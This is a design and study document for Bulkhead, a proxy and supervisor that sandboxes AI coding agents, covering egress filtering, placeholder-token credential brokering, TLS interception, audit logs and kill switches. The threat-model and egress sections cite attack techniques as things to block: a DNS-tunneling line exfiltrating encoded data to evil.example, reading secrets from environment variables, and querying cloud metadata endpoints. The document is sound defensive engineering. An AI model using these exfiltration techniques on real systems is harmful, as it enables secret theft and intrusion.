# Bulkhead — Architecture & Engineering Foundations

> Status: Living technical design & study notes (pre-code).
> Working rule: **Compose existing primitives; build only the missing control-plane seam.** Individual protocol and runtime deep-dives will become focused RFCs under `docs/rfcs/` as each area is studied and verified.

---

## 1. Core Thesis: One Boundary Plane, Four Capabilities

Raw execution sandboxes (OS-native process sandboxes, containers, microVMs) isolate compute, but enterprise teams adopting AI coding agents still hit four operational gaps:

1. **Network & covert-channel egress control** (DNS tunneling, raw IPs, cloud metadata endpoints).
2. **Zero-secret credential brokering** (keeping real credentials outside the agent's memory and environment, including non-Bearer protocols like AWS SigV4 and Git).
3. **Tamper-evident observability & deterministic kill switches** (out-of-band audit trails and sub-second containment).
4. **Permission-rollout governance, configurable budgets & agent autonomy telemetry** (measuring how permission subsets affect agent performance, tool/API call volume, LLM token burn, and autonomous working minutes—with budget and accounting rules configured declaratively by policy owners).

Rather than building four separate tools—or rewriting OS sandboxes and microVM managers from scratch—Bulkhead collapses these concerns into **one out-of-sandbox boundary plane** with narrow, swappable interfaces over existing open-source runtimes and enterprise backends:

```mermaid
flowchart LR
    subgraph Untrusted["Untrusted Sandbox (nono / microsandbox / Docker / Cloud / Internal)"]
        Agent["AI Agent Process (Claude, Codex, Internal)"]
        Work["Workspace + Placeholder Env Vars"]
    end

    subgraph Trusted["Trusted Host Boundary Plane (Bulkhead)"]
        Proxy["L7 Proxy + DNS Gate (Egress, Budgets, Credential Injection)"]
        Sup["Supervisor + Kill Switch (Lifecycle, Tripwires, Lease Revocation)"]
        Policy["Policy Engine (Allowlists, Scopes, Call Caps, Cedar/Rego)"]
        Creds["Credential Provider (Keychain / Vault / STS / OIDC)"]
        Audit["Append-Only Audit Sink (Hash-Chained JSONL / OTel)"]
    end

    subgraph External["External / Enterprise Systems"]
        LLM["LLM APIs"]
        API["GitHub / AWS / Internal APIs"]
    end

    Agent -->|"HTTP/S + DNS (No Direct Internet)"| Proxy
    Proxy --> Policy
    Proxy --> Creds
    Proxy --> Audit
    Proxy -->|"Tripwire / Budget Event"| Sup
    Sup -->|"Atomic Lease Revoke (<1ms)"| Proxy
    Sup -->|"Kill Process Tree / Stop VM"| Untrusted
    Sup --> Audit
    Proxy -->|"Real Scoped Creds"| LLM
    Proxy -->|"Real Scoped Creds"| API
```

### Why collapsing the data plane matters
- Every outbound request crosses the boundary proxy: that provides a **single choke point** for policy checks, credential injection, call-budget enforcement, and ground-truth telemetry.
- The supervisor owns both the **sandbox lifecycle** and the **proxy session lease**: terminating a misbehaving run revokes credentials *before* the process tree finishes dying.
- The CLI (`bulkhead`) is strictly the **developer interface** on top of this boundary plane, not the security boundary itself.

---

## 2. Build vs. Adopt: Don't Reinvent the Wheel

Mature open-source projects and Rust crates already solve much of the low-level isolation, proxying, DNS, and policy-evaluation plumbing. Bulkhead's rule is to **embed or wrap proven open-source components** and invest custom engineering strictly in the integration, governance, and experimentation seams that no single tool unifies.

### 2.1 Existing Open-Source Building Blocks to Adopt or Study

| Layer | Existing OSS Project / Rust Crate | License / Language | What It Already Solves | How Bulkhead Uses It |
| :--- | :--- | :--- | :--- | :--- |
| **Local OS Sandboxing** | [`nolabs-ai/nono`](https://github.com/nolabs-ai/nono) (`nono` crate) | Apache-2.0 / Rust | Kernel-enforced deny-by-default `CapabilitySet` sandboxing via Linux Landlock (5.13+ FS, 6.7+ net, seccomp fallback) and macOS Seatbelt (including Mach Keychain service blocks); exposes `CapabilitySet::block_dns()` and a hash-chained/Merkle audit recorder (sensitive-path blocklists like `~/.ssh`/`~/.aws` are policy-layer rules in `nono-cli`, not hardcoded in the library). | **Embed** the `nono` crate (`default-features = false`) in `bulkhead-runtime` via a single-threaded re-exec launcher with pre-spawn `env_clear()`, FD sweep `>= 3`, and `.proxy_only(port).block_dns()` (closing macOS `mDNSResponder` DNS leaks that `nono-cli` leaves open). See [RFC-001](rfcs/001-nono-evaluation.md). |
| **Local Phantom-Token & MITM Proxy** | `nono-proxy` (part of `nolabs-ai/nono`) | Apache-2.0 / Rust | Host-side `CONNECT` domain allowlists, reverse-proxy phantom-token injection, ephemeral-CA TLS MITM (HTTP/1.1, HTTP/2, WebSocket), AWS SigV4 re-signing, SPIFFE/OAuth2, DNS-rebinding defense, and hardcoded cloud metadata blocks. | **Reference, do not embed.** Verified in [RFC-001](rfcs/001-nono-evaluation.md): `nono-proxy` lacks `<1ms` active-stream/H2 revocation on `shutdown()`, non-refilling L7 call budgets/retry metrics, fail-closed `AuditSink`, and pluggable `PolicyEngine`/`CredentialProvider` traits, while pinning `rustls = "=0.23.46"` and pulling `262` distinct normal crates (`362` raw w/ `(*)`). Build Bulkhead's thin L7 broker seam in `bulkhead-broker` reusing its edge-case hardening patterns (validated in [RFC-004](rfcs/004-broker-budget-revocation.md)). |
| **Self-Hosted MicroVMs** | [`microsandbox`](https://github.com/microsandbox/microsandbox) (`microsandbox` crate) | Apache-2.0 / Rust | Embeddable async Rust library booting OCI images inside hardware-isolated microVMs in <100ms (KVM on Linux, Apple Hypervisor on macOS, WHP on Windows) with network policies and host secret injection. | **Embed** as Bulkhead's local/self-hosted hardware-isolation `Runtime` adapter. Do not write VMM/Firecracker plumbing. |
| **Container / K8s Egress & Cloud Sandboxes** | [`OpenSandbox`](https://open-sandbox.ai) (`components/egress/`), [`E2B`](https://github.com/e2b-dev/e2b) | Apache-2.0 | `OpenSandbox` implements `dns+nft` sidecar egress (dropping `CAP_NET_ADMIN` from the agent) + transparent TLS MITM proxy + upstream proxy chaining; `E2B` provides snapshot-warmed cloud Firecracker sandboxes. | **Wrap** as cloud/K8s `Runtime` adapters and reuse the `dns+nft` sidecar topology for Linux container runs. |
| **MITM HTTP/1, HTTP/2 & WebSocket Proxy** | [`hudsucker`](https://github.com/omjadas/hudsucker) | MIT / Apache-2.0 / Rust | Programmable Rust MITM proxy over `hyper` + `rustls` with dynamic certificate generation and HTTP/1, HTTP/2, and WebSocket interception. | **Do not adopt; build thin seam.** Audited in [RFC-002](rfcs/002-agent-tool-compatibility.md): `hudsucker v0.25.0` pulls dual crypto (`ring` + `aws-lc-rs`, `142` distinct normal crates), detaches `CONNECT` tasks (`graceful_shutdown()` only), reuses the CA key for leaf certs, forces `HTTP_11` in `normalize_request`, and mutates responses in `decode_response`. Build Bulkhead's thin MITM seam directly over `tokio-rustls` + `rcgen` (`aws_lc_rs`, `AKI`/`SKI`) + `hyper-util` (verified `9.3 MB`, `163` distinct normal crates / `+45` above `nono`'s `118` in spike, `0` post-revocation chunks across `160/160` H1/H2 SSE streams). |
| **DNS Filtering Proxy** | [`hickory-dns`](https://github.com/hickory-dns/hickory-dns) | MIT / Apache-2.0 / Rust | Pure-Rust DNS server, resolver, and DoT/DoH/DoQ library ecosystem. | **Defer to Stage 3 (not mandatory for v0.1).** Verified in [RFC-002](rfcs/002-agent-tool-compatibility.md): proxied CLIs/SDKs (`curl`, `git`, `gh`, `node` v24 with `NODE_USE_ENV_PROXY=1`, `python3`) bypass local `getaddrinfo()` under `nono` `.block_dns()`. Use `hickory-dns` in Stage 3 for Linux `dns+nft` containers and non-HTTP protocols. |
| **Policy Engines** | [`cedar-policy`](https://github.com/cedar-policy/cedar) (AWS Cedar), [`regorus`](https://github.com/microsoft/regorus) (OPA Rego) | Apache-2.0 / MIT / Rust | Pure-Rust, zero-sidecar fine-grained authorization and OPA/Rego policy evaluation. | **Plug in** behind Bulkhead's `PolicyEngine` trait for enterprise policy-as-code compatibility. |
| **Observability & Secret Hygiene** | `opentelemetry`, `tracing`, `secrecy`, `zeroize` | MIT / Apache-2.0 / Rust | Standard OTel export, structured logging, compile-time secret redaction, and memory zeroization on drop. | **Use directly** in `bulkhead-core` and `bulkhead-watch`. |

### 2.2 Related Reference Projects to Study for Gaps & Prior Art
Before writing custom code in any area, inspect the architecture and known limitations of related OSS projects:
- `agentcage/agentcage` — defense-in-depth proxy sandbox with TLS inspection and Podman/Lima/Apple Container backends.
- `infisical/agent-vault` & `kcosr/agent-access-broker` — centralized credential brokers scoping upstream API calls for agents.
- `stashbase/agent-proxy` — lightweight local placeholder-token TLS interception proxy.
- `agentoperations/agent-access-control` — Kubernetes Gateway API + MCP gateway security layer using `AgentPolicy` CRDs.

### 2.3 What Bulkhead Actually Builds (The Missing Seam)
With isolation and low-level protocol crates adopted rather than rebuilt, Bulkhead focuses on four high-leverage layers:

1. **Developer-First CLI & Unified Governance Control Plane:** Give developers a zero-ceremony wrapper (`bulkhead run`) while giving SecOps and platform owners one declarative policy and telemetry contract across `nono` (laptop), `microsandbox` (local microVM), Docker/`OpenSandbox`/`E2B` (CI/cloud), and internal company runners.
2. **Policy-Configurable Budgets, Permission-Subset Governance & Autonomy Telemetry:** Passively measure LLM token consumption, autonomous working minutes, tool/API call volume, and post-denial adaptation/thrashing at the L7 boundary—letting policy owners evolve permission subsets (`mode: audit` -> `mode: enforce`) and configure budget/accounting rules without instrumenting the agent.
3. **Zero-Secret & Enterprise Credential Plumbing:** A pluggable `CredentialProvider` supporting Keychain, HashiCorp Vault, OIDC federation, AWS STS/SigV4, and Git HTTPS/SSH, paired with atomic `<1ms` session lease revocation.
4. **Modular Conformance & Contributor-Friendly Extension Seams (`redteam/` + narrow traits):** Keep security hardening, LLM provider usage parsers, credential backends, and runtime adapters modular so open-source contributors and AI coding agents can add and verify integrations incrementally.

### 2.4 Pragmatic Security & Open-Source Extensibility Philosophy
Bulkhead does **not** block initial releases on solving every OS or protocol security corner case from scratch:
- **Baseline safety from proven building blocks:** Reusing `nono`, `microsandbox`, `OpenSandbox`, `hickory-dns`, and `secrecy`/`zeroize` provides immediate defense-in-depth for v0.1 without custom kernel or crypto code.
- **Designed for dynamic human & AI-agent contributions:** Every extension point (`Runtime`, `CredentialProvider`, `PolicyEngine`, `AuditSink`, `LlmUsageExtractor`, and declarative `redteam/` probes) is isolated behind a narrow trait with a self-contained conformance test harness. Contributors—both human engineers and coding agents—can add a new model provider's token parser, harden an OS kill-switch edge case, or plug in a new sandbox runtime in one isolated module without rewriting the core broker or supervisor.

---

## 3. Threat Model & Explicit Non-Goals

### Trust Assumptions
| Component | Trust Level | Rationale |
| :--- | :--- | :--- |
| Agent process & child tools (`bash`, `git`, `curl`, test runners) | **Untrusted** | Subject to prompt injection from issues, PR comments, dependency READMEs, or web pages ("Confused Deputy"). |
| Repository contents & workspace files | **Untrusted** | May contain malicious instructions, poisoned `.git/hooks`, or scripts designed to exfiltrate environment secrets. |
| Bulkhead supervisor, proxy, policy files, audit sink | **Trusted** | Runs outside the sandbox filesystem, network namespace, and process tree. |
| Host kernel & hypervisor | **Trusted** | Kernel or hypervisor 0-days are outside Bulkhead's scope. |

### In-Scope Threats
- **Secret exfiltration:** Agent reading env vars (`printenv`, `/proc/self/environ`), dumping tokens to stdout/logs, or sending tokens to an attacker-controlled host.
- **Credential over-use / lateral movement:** Agent using a valid token outside its intended scope (e.g., `DELETE` requests, accessing another GitHub org, querying cloud metadata `169.254.169.254`).
- **Covert egress channels:** DNS tunneling (`<encoded-secret>.attacker.com`), direct-to-IP HTTPS, IPv6 fallback, DNS-over-HTTPS (DoH), DNS-over-TLS (DoT).
- **Control tampering:** Agent editing local logs, modifying policy config, or mutating `.git/hooks` / `.github/workflows`.
- **Runaway loops & resource abuse:** Infinite API retries, excessive external calls, or detached background child processes surviving termination.

### Explicit Non-Goals (Out of Scope)
- **Preventing authorized-scope semantic mistakes:** If policy permits `POST /repos/my-org/app/pulls`, Bulkhead does not verify whether the PR code is bug-free.
- **Replacing enterprise IAM or kernel isolation:** Bulkhead composes with `nono`, `microsandbox`, containers/microVMs, and enterprise IAM; it does not write a hypervisor or replace Vault/Okta.
- **Stopping covert exfiltration through allowed channels:** If policy permits posting comments on a public repo, an agent could still paste workspace code into a comment. (Content DLP is a separate layer with distinct false-positive trade-offs.)

---

## 4. Deep Dive: Network & Egress Boundaries (L3 / L4 / L7 + DNS)

### 4.1 Why HTTP-only filtering fails
- **DNS tunneling:** Even with TCP/80 and TCP/443 blocked, standard `getaddrinfo()` lookups can exfiltrate data via subdomains (`dig 736563726574.evil.example`).
- **Direct-to-IP & IPv6 bypasses:** An allowlist enforced only on DNS is bypassed if the agent connects directly to a hardcoded IPv4/IPv6 address, or uses public DoH (`1.1.1.1:443`, `dns.google`) or DoT (port `853`).
- **Cloud metadata endpoints:** Link-local endpoints (`169.254.169.254`, AWS IPv6 `fd00:ec2::254`, ECS task metadata `169.254.170.2`, GCP `metadata.google.internal`) hand out cloud IAM credentials over plain HTTP and must be blocked unconditionally.

### 4.2 Why L4 connection counting is broken for modern APIs
HTTP/1.1 keep-alive and HTTP/2 multiplexing reuse a single TCP connection (and a single `CONNECT api.anthropic.com:443` tunnel) for dozens of sequential or concurrent API calls.
- Counting TCP connections severely under-counts actual API calls.
- Both **method/path security scoping** and **accurate call budgeting / model A/B metrics** require **L7 visibility** (individual HTTP requests, routes, and response status codes).

### 4.3 OS & Runtime Asymmetry: Enforcing "No Bypass"
Setting `HTTP_PROXY` is **advisory**, not a security boundary—any process can ignore it and open a raw socket unless the sandbox runtime physically blocks direct egress.

| Execution Environment | How Direct Egress Is Blocked | Key Caveats & Engineering Details |
| :--- | :--- | :--- |
| **Linux (Containers / Sandboxes)** | Dedicated network namespace (`CLONE_NEWNET`) with no default route, or sidecar sharing netns with `nftables` default-deny egress (`dns+nft` pattern); proxy exposed over loopback or Unix socket. | Only the sidecar/setup step holds `CAP_NET_ADMIN`; the agent drops all capabilities. Must filter both `ip` and `ip6` (`inet` table in `nftables`). Landlock network filtering requires Linux kernel 6.7+. |
| **macOS (Developer Laptops)** | Seatbelt via `nono` (`NetworkMode::ProxyOnly`) allowing network sockets *only* to the local Bulkhead proxy port or Unix domain socket. | `pf` on macOS requires root and is host-global (poor fit for an unprivileged per-session dev CLI). Seatbelt works per-process without root, though Apple marks legacy `sandbox-exec` as deprecated—isolating it behind Bulkhead's `Runtime` trait keeps macOS adaptable. |
| **MicroVMs (`microsandbox` / Firecracker)** | Guest VM has no routable external interface; all traffic exits via host-terminated networking/`vsock` routed strictly through the boundary proxy + DNS gate. | Strongest isolation: even a compromised guest kernel cannot bypass the host proxy. |

---

## 5. Deep Dive: Zero-Secret Credential Brokering

Passing `GITHUB_TOKEN`, `AWS_ACCESS_KEY_ID`, or `OPENAI_API_KEY` as environment variables into an agent process guarantees that a prompt injection can steal them. The invariant is simple to state and subtle to implement across real protocols: **real secrets never enter the sandbox's memory space.**

### 5.1 Three Brokering Patterns & Their Trade-Offs

#### Pattern A: Per-Upstream Local Reverse Proxy (No TLS MITM)
The broker exposes local listeners (`http://127.0.0.1:<port>/openai`, `http://127.0.0.1:<port>/github`, or Unix sockets). The agent receives:
- `OPENAI_BASE_URL=http://127.0.0.1:<port>/openai`
- `OPENAI_API_KEY=bk_ph_<session>_openai`

The broker validates the placeholder, strips it, injects the real `Authorization` header, and connects upstream over standard TLS.

- **Pros:** Zero TLS CA friction; clean SSE streaming; compatible with binaries that pin certificates; fastest safe starting point.
- **Cons:** Only covers SDKs/CLIs that respect a custom base URL (`*_BASE_URL`, `GITHUB_API_URL`). Tools with hardcoded HTTPS hostnames require Pattern B.

#### Pattern B: Ephemeral MITM TLS Forward Proxy (`tokio-rustls` + `rcgen` + `hyper-util`)
For arbitrary HTTPS clients (`curl`, `git`, `node`, `python3`, custom scripts), a plain `CONNECT` tunnel cannot inspect headers or paths:
1. At session start, mint an **ephemeral per-session root CA** in memory (`ECDSA P-256`, `BasicConstraints::Constrained(0)`, `KeyUsage::KeyCertSign`, RFC 5280 `SKI`, short session validity `now - 5m`..`now + 24h`; never reused across sessions).
2. Write the combined CA bundle (`system roots + ephemeral CA`) into a host-owned `AccessMode::Read`-only directory and inject its path into the sandbox (`SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `NODE_EXTRA_CA_CERTS`, `CURL_CA_BUNDLE`, `GIT_SSL_CAINFO`, `DENO_CERT`, `AWS_CA_BUNDLE`, `GRPC_DEFAULT_SSL_ROOTS_FILE_PATH`, plus `NODE_USE_ENV_PROXY=1` and `GODEBUG=netdns=go`).
3. On `CONNECT host:443`, enforce constant-time `Proxy-Authorization` (supporting preemptive Basic and keep-alive `407` challenge-response on missing credentials for `git`, with a bounded per-connection `407` cap) and the host allowlist first. If credential-managed or L7-budgeted, dynamically mint a distinct-keypair leaf cert (`IsCa::NoCa`, `KeyUsage::DigitalSignature`, `EKU: serverAuth`, RFC 5280 `AKI`, short session validity `now - 5m`..`now + 24h`, cached in memory), terminate TLS, serve HTTP/1.1 & HTTP/2 via `hyper-util` auto-builder bound to `SessionLease`, swap placeholders, and forward upstream.
4. For allowed hosts that need neither credential injection nor L7 budgeting, optionally support **TLS passthrough**.

- **Real failure modes verified in [RFC-002](rfcs/002-agent-tool-compatibility.md):**
  - **macOS Go `Security.framework` & custom trust stores:** On macOS, Go binaries using default system verification (`gh 2.80.0` / `go1.25.1`) call `SecTrustEvaluateWithError` and ignore `SSL_CERT_FILE`, `SSL_CERT_DIR`, and `GODEBUG=x509usefallbackroots=1` (while Linux Go honors `SSL_CERT_FILE`). Static Rust binaries using `webpki-roots` similarly ignore `SSL_CERT_FILE`. Use Pattern A (path-prefixed `*_BASE_URL` routes) for LLM SDKs and HTTP base-URL tools—noting that `gh` Pattern A is partial (`gh api http://...` only, omitting `GH_TOKEN` over `http://`, which conflicts with `require_placeholder = true` unless explicit header injection or relaxed route auth is configured)—and run inside a Linux microVM/container (`microsandbox`) for full macOS Go CLI (`gh`) support.
  - **Per-tool CA env vars & strict X.509:** Apple `git` ignores `SSL_CERT_FILE` (requires `GIT_SSL_CAINFO`), Node v24 ignores `SSL_CERT_FILE` (requires `NODE_EXTRA_CA_CERTS` + `NODE_USE_ENV_PROXY=1`), and OpenSSL 4.1.1 (`python3` 3.15) rejects leaf certs lacking `AuthorityKeyIdentifier`.
  - **Streaming bodies (SSE / WebSockets) & compression:** LLM APIs stream compressed (`gzip`/`br`) Server-Sent Events (`text/event-stream`). The proxy must stream raw wire chunks untouched to the client while passively teeing chunks into a side-channel streaming decompressor + `LlmUsageExtractor`.
  - **Host/header spoofing:** Validate placeholder-to-host binding against verified TLS SNI (allowing RFC 6066 omission on IP literals), `CONNECT` authority, and HTTP `Host` / `:authority` (with case/default-port normalization, rejecting HTTP/1.1 absolute-form mismatches and HTTP/2 `:authority` vs. `Host` mismatches per RFC 9113 §8.3.1 with `400`/`403`). If an agent sends a placeholder to any unapproved host, **strip the placeholder, block the request, and fire a security tripwire**.

#### Pattern C: Non-Bearer & Signed Protocols (Where Placeholder Swap Fails)
Header string substitution only works for Bearer/API-key auth. Real enterprise workflows hit two major exceptions:

1. **AWS SigV4:**
   AWS signs requests with HMAC-SHA256 over the canonical request (method, path, query, signed headers, payload hash) using `AWS_SECRET_ACCESS_KEY`. Swapping a placeholder in transit invalidates the signature.
   - **Option 1 (Short-Lived Credential Vending):** Expose a local ECS/IMDS-compatible endpoint (`AWS_CONTAINER_CREDENTIALS_FULL_URI` + `AWS_CONTAINER_AUTHORIZATION_TOKEN`). The broker calls AWS STS `AssumeRole` with a tight inline session policy and short TTL (e.g., 15m). *Trade-off:* the temporary token enters the sandbox, bounding blast radius by TTL and IAM session policy rather than zero-secret isolation.
   - **Option 2 (SigV4 Re-Signing Proxy):** The agent signs with a dummy keypair; the proxy verifies the dummy signature and re-signs the outbound request with real/STS credentials. True zero-secret, at higher complexity (must handle `UNSIGNED-PAYLOAD` and chunked S3 uploads).

2. **Git over SSH:**
   SSH (`git@github.com:org/repo.git`) is end-to-end encrypted and opaque to HTTP proxies.
   - **Option 1 (Prefer HTTPS):** Rewrite SSH remotes to HTTPS via `GIT_CONFIG_*` (`url.https://github.com/.insteadOf=git@github.com:`) and broker GitHub credentials through the HTTP proxy with org/repo path scoping.
   - **Option 2 (Filtered SSH Agent Proxy):** Expose a restricted `SSH_AUTH_SOCK` proxy, though scoping down to specific git refs/operations is much coarser than HTTPS.

### 5.2 Placeholder Hygiene
- Format placeholders with a recognizable prefix and high-entropy random suffix per session: `bk_ph_v1_<session_short_id>_<random_128bit>`.
- Never store real credentials in plain Rust `String`s implementing `Display`/`Debug`—wrap them in `secrecy::SecretString` (zeroized on drop, redacted in logs).
- Prefer **short-lived, least-privilege upstream tokens** even inside the broker (GitHub App installation tokens scoped to one repo, OIDC-federated tokens) over static personal access tokens.

---

## 6. Deep Dive: Tamper-Evident Observability, Budgets & Kill Switches

### 6.1 Out-of-Band Tamper-Evident Audit Log
An audit log inside the agent's writable workspace can be edited or truncated by a compromised agent.
- **Location:** Written strictly by the trusted host boundary plane to a path/sink unreachable from the sandbox.
- **Format:** Structured, append-only JSONL locally, with a pluggable `AuditSink` trait for OpenTelemetry / SIEM export.
- **Local tamper evidence:** Include a monotonic sequence number (`seq`), UTC timestamp, session/experiment ID, and a **SHA-256 hash chain** (`prev_hash`, `entry_hash`) verifiable via `bulkhead audit verify`.
- **Recorded fields:** Request method, host, path, traffic class, policy rule matched, decision (`allow`, `deny`, `budget_exceeded`, `tripwire`), latency breakdown, bytes up/down, and credential *slot name* (never raw secret values).

### 6.2 Fail-Closed Semantics
- **Policy parse/load error:** Refuse to start sandbox.
- **Proxy crash or panic:** Supervisor detects exit and terminates the sandbox immediately.
- **Audit sink failure (disk full / OTel collector down / writer `EIO`):** Enforced strictly as `failure_mode = "fail_closed"` in v0.1 (degraded buffering modes deferred past v0.1): once the bounded ring buffer fills, block new outbound requests (`503`) rather than running blind; on an unrecoverable audit writer `EIO`, the broker revokes the session immediately (exit `121`).
- **Unknown host / missing rule:** Default-deny.

### 6.3 Atomic Two-Phase Kill Switch
Stopping a rogue agent requires two actions in strict order:

1. **Phase 1 — Logical Revocation (`< 1ms`, zero I/O):**
   Flip the session's atomic state to `REVOKED` inside the proxy/broker:
   - Reject all new requests immediately.
   - Drop/reset all active keep-alive and streaming sockets for the session.
   - Invalidate placeholder mappings and short-lived credential leases.
   - Always execute Phase 1 logical revocation **before** synchronous `DiskBarrier` (`File::sync_data()` — `fcntl(F_FULLFSYNC)` on macOS, `fdatasync()` on Linux) so disk I/O never widens the containment window.
   *(Even if OS process teardown or audit sync lags by tens or hundreds of milliseconds, the agent is instantaneously deaf and credential-less.)*

2. **Phase 2 — Execution Termination (`< 200ms`):**
   Sending `SIGKILL` to the agent's root PID is insufficient—a child calling `setsid()` or double-forking survives as an orphan.
   - **Linux:** Put the sandbox in a dedicated **cgroup v2** and write `1` to `cgroup.kill` (kernel-atomic kill of the entire process hierarchy, zero fork-bomb race). Fallback: PID namespace teardown.
   - **macOS:** Spawn as a new process group leader (`setpgid(0, 0)`) and signal the group (`kill(-pgid, SIGKILL)`). *Documented macOS caveat:* an unprivileged child calling `setsid()` escapes the process group; running inside `microsandbox` or a container closes this gap on macOS.
   - **Containers / MicroVMs:** Invoke runtime hard-stop/destroy API (`microsandbox` stop, `docker kill`, Firecracker VM stop).

### 6.4 Security Tripwires vs. Policy-Configurable Budgets (Critical Distinction)
Do not conflate **security violations** with **operational/governance budgets**, and do not hardcode budget policy in Rust when different organizations need different accounting rules:

| Mechanism | Trigger Examples | Action | HTTP Status / Signal |
| :--- | :--- | :--- | :--- |
| **Security Tripwire** | Request to `169.254.169.254`; placeholder sent to unapproved host; `>N` policy-denied egress bursts; high-entropy DNS burst; write attempt to `.git/hooks` | Immediate **Two-Phase Kill** + incident snapshot in audit log | Connection dropped / `403` + immediate session termination |
| **Configurable Budget Cap** | External/tool calls `> max_calls`; LLM tokens `> max_tokens`; autonomous runtime `> max_autonomous_minutes`; egress bytes `> max_bytes` | Configured declaratively by the policy owner: `audit` (log `would_exceed` and continue), `soft_deny` (return deterministic error to observe how the agent adapts), or `hard_stop` (cleanly halt run with `BUDGET_EXCEEDED`) | Shadow pass (`audit`), `403` / `429` (`soft_deny` with `X-Bulkhead-Budget-Exhausted`), or clean run termination (`hard_stop`) |

**Configurable Accounting & SDK Retry Amplification:**
Standard SDKs (`anthropic`, `openai`, `botocore`, `octokit`) automatically retry `429` and `5xx` responses with exponential backoff.
- Counting budget-cap retries against a security tripwire makes normal SDK behavior look like an attack.
- Policy owners control accounting behavior declaratively: which endpoints count as billable inference turns vs. auxiliary calls (`/v1/models`, `count_tokens`), whether transient upstream `5xx` errors consume budget (`charge_on_upstream_5xx: false` by default), and whether exhaustion returns non-retryable `403`, retryable `429`, or `hard_stop`.
- Track `admitted_calls`, `raw_requests`, `budget_rejected_calls`, and concurrent-safe `retry_amplification_count` separately so reports distinguish new post-cap tool attempts from SDK retry loops.

---

## 7. Deep Dive: Permission-Subset Governance, Agent Autonomy & Performance Telemetry

Because the boundary plane observes all outbound L7 traffic and supervises the session lifecycle outside the agent process, it gives platform and security leaders **zero-instrumentation operational telemetry** on how agents actually behave as tools and permissions evolve.

### 7.1 Governance & Rollout Questions Bulkhead Answers
- **Permission-subset impact:** *"If we ship a runtime agent without permissions X and Y—or restrict it to read-only GitHub + internal search—how many tool calls and tokens does it consume, how long can it work autonomously, and does it complete tasks cleanly or burn 60k extra tokens trying workarounds?"*
- **Shadow-to-enforce rollouts (`mode: audit` -> `mode: enforce`):** *"Which external hosts, HTTP methods, and credentials are developers' agents actually using today, and what breaks if we tighten the policy next week?"*
- **Model, harness & budget trade-offs:** Compare how different models, harnesses (`claude`, `codex`, internal runners), or budget modes (`403` soft-deny vs. `hard_stop`) perform under identical permission profiles.

### 7.2 Boundary-Captured Telemetry Schema
Every run emits a structured summary keyed by `(run_id, policy_id, policy_version, mode, model, harness, runtime)` (plus optional `experiment_id` / `arm` tags for controlled comparisons):
- **Token & inference consumption (passively extracted via `LlmUsageExtractor`):**
  - `input_tokens`, `output_tokens`, `cache_read_tokens`, `cache_write_tokens`, `total_tokens` parsed in-flight from LLM JSON and SSE `usage` frames (Anthropic, OpenAI, Gemini, internal gateways) with zero agent code changes.
  - `llm_turns` (billable inference requests) tracked separately from `llm_auxiliary_calls` (`/v1/models`, `count_tokens`, health checks).
- **Autonomy & time breakdown:**
  - `autonomous_active_ms` (active autonomous working duration; `session_wall_ms = autonomous_active_ms + human_idle_ms` per [RFC-006](rfcs/006-ux-policy-governance-telemetry.md)).
  - `llm_inference_wait_ms` vs. `tool_and_local_exec_ms` vs. cumulative `proxy_overhead_ms` (disjoint interval-union buckets summing to `autonomous_active_ms`), plus per-request `proxy_pre_us` (`p50`, `p95`, `p99`).
  - `termination_reason` (`completed`, `agent_error`, `config_error`, `audit_fail_closed`, `budget_exceeded`, `tripwire_killed`, `timeout`, `runtime_error`, `signal_terminated`).
- **Permission & tool/API activity by traffic class (`llm`, `scm`, `cloud`, `registry`, `internal`):**
  - `admitted_calls`, `raw_requests`, `bytes_egress`, `bytes_ingress`, and `dns_queries` (allowed vs. denied FQDNs).
  - `policy_denied_calls` (or `would_deny_calls` in `mode: audit`) and `budget_rejected_calls` (or `would_exceed_budget_calls`).
  - **Permission-friction / thrashing indicators:** `post_denial_calls` and `post_denial_tokens` (activity spent adapting or looping *after* hitting a permission denial or soft budget cap), `attempt_to_admitted_ratio`, and `retry_amplification_count`.

### 7.3 Keeping Comparisons Fair & Low-Overhead
- **Clean trial state (when running controlled comparisons):** Isolate both a clean `git worktree` and ephemeral `$HOME` / `$XDG_CACHE_HOME` state so cached agent memory (`~/.claude`, `~/.codex`) or build artifacts do not leak across policy arms.
- **Session-pooled upstream connections:** Reuse upstream keep-alive / HTTP/2 connections within a session (pinned to DNS-validated IPs and bound to the session `CancellationToken`) so per-request TLS handshakes do not inflate `llm_inference_wait_ms`.
- **Configurable traffic classification:** Map hosts and routes declaratively to traffic classes and inference vs. auxiliary roles in policy rather than hardcoding provider URLs in core logic.

---

## 8. Two Core Personas: Developer UX & SecOps Governance

Security and governance tooling fails in practice when developers bypass it due to friction or when security directors cannot adapt rules without code changes:

1. **For the Developer — Zero-Ceremony Execution & Legible Feedback:**
   - Wrap an existing agent command directly (`bulkhead run -- claude ...` or `bulkhead run --policy team.toml -- ...`).
   - Every blocked or budget-capped response returns structured headers (`X-Bulkhead-Event-Id`, `X-Bulkhead-Rule`, `X-Bulkhead-Reason`) and prints an actionable host-side line + end-of-run summary (autonomous time, tokens, calls, and exact rule hits):
     ```text
     [bulkhead] BLOCKED event=42 rule=gh-org-scope: DELETE api.github.com/repos/other-org/x
     ```
2. **For the SecOps / Platform Director — Configurable Policy Evolution & Rollout Visibility:**
   - **Shadow mode first (`mode: audit` vs. `mode: enforce`):** Roll out a candidate permission subset in `audit` mode to capture baseline token burn, autonomous minutes, tool-call distributions, and *would-block* events—while still keeping hard safety floors (cloud metadata block, zero-secret placeholder binding) active.
   - **Policy-owned budgets & accounting:** Thresholds (tokens, autonomous minutes, call caps per traffic class) and accounting semantics (`403` vs. `429` vs. `hard_stop`, `charge_on_upstream_5xx`) live in declarative policy config, versioned alongside permission subsets so metrics track how agent behavior evolves across policy revisions.
3. **Blueprints Come Last:**
   Start with **one minimal declarative TOML policy file** (`bulkhead.toml`, specified in [RFC-006](rfcs/006-ux-policy-governance-telemetry.md)) as a forcing function for v0.1. Build reusable preset packs (`python-dev`, `ci-pr-agent`, org templates) only after the core developer and SecOps workflows prove clean.

---

## 9. Rust Workspace Architecture & Staged Learning Plan

### Why Rust fits
- **Single static binary:** Zero runtime dependencies for local CLI usage and minimal container/microVM sidecars.
- **Native integration with the strongest OSS building blocks:** `nono`, `microsandbox`, `tokio-rustls`, `rcgen`, `hyper`, `hickory-dns`, `cedar-policy`, and `regorus` are all Rust crates.
- **Compiler-enforced boundaries:** A Cargo workspace enforces dependency direction at compile time, traits formalize swappable adapters, and `secrecy::SecretString` prevents accidental secret leakage in logs.

### Target Cargo Workspace Layout
```text
bulkhead/
├── Cargo.toml                  # Workspace manifest
